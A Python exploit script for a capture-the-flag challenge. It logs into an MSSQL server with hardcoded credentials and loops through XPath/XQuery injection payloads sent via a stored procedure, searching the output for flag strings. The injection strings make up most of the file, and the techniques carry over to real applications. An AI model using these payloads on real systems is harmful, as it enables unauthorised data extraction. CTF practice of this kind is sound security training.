#!/usr/bin/env python3
import os
import re
import secrets
import sys

import pymssql

HOST = "challenges.ringzer0ctf.com"
PORT = 10375
USER = "worker"
PASSWORD = "NorthSec2023!"
DATABASE = "god"


PAYLOADS = [
    ("all_workers_or", '" or "1"="1'),
    ("all_descendants_or", '" or "1"="1"]/descendant-or-self::node()[@name="'),
    ("first_worker", '" or position()=1 or "a"="b'),
    ("variable_boolean", '" or string-length(sql:variable("@flag")) > 0 or "a"="b'),
    ("column_boolean", '" or string-length(sql:column("w.flag")) > 0 or "a"="b'),
    ("variable_eq_prefix", '" or substring(sql:variable("@flag"),1,5)="FLAG-" or "a"="b'),
    ("column_eq_prefix", '" or substring(sql:column("w.flag"),1,5)="FLAG-" or "a"="b'),
    ("variable_bad_int", '" or xs:int(sql:variable("@flag"))=0 or "a"="b'),
    ("column_bad_int", '" or xs:int(sql:column("w.flag"))=0 or "a"="b'),
    ("element_after_comma", '", <flag>{ sql:variable("@flag") }</flag>, "'),
    ("paren_sequence", '"]/(., <flag>{ sql:variable("@flag") }</flag>)[@name="'),
]


def call_proc(cur, workername):
    cur.execute("EXEC [god].[dbo].[GetWorkerProperty] %s", (workername,))
    out = []
    while True:
        if cur.description:
            names = [c[0] for c in cur.description]
            out.extend(dict(zip(names, row)) for row in cur.fetchall())
        if not cur.nextset():
            break
    return out


def main():
    nonce = os.environ.get("VERIFY_NONCE") or secrets.token_hex(8)
    print(f"NONCE={nonce}")
    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database=DATABASE,
        login_timeout=15,
        timeout=30,
        charset="UTF-8",
    )
    cur = conn.cursor()
    for name, payload in PAYLOADS:
        print(f"\n## {name}")
        print(f"payload={payload!r}")
        try:
            result = call_proc(cur, payload)
            print(repr(result))
            text = repr(result)
            found = re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", text)
            if found:
                print("FOUND=" + ",".join(dict.fromkeys(found)))
        except Exception as exc:
            print(f"ERROR {type(exc).__name__}: {exc}")
    conn.close()
    return 0


if __name__ == "__main__":
    sys.exit(main())
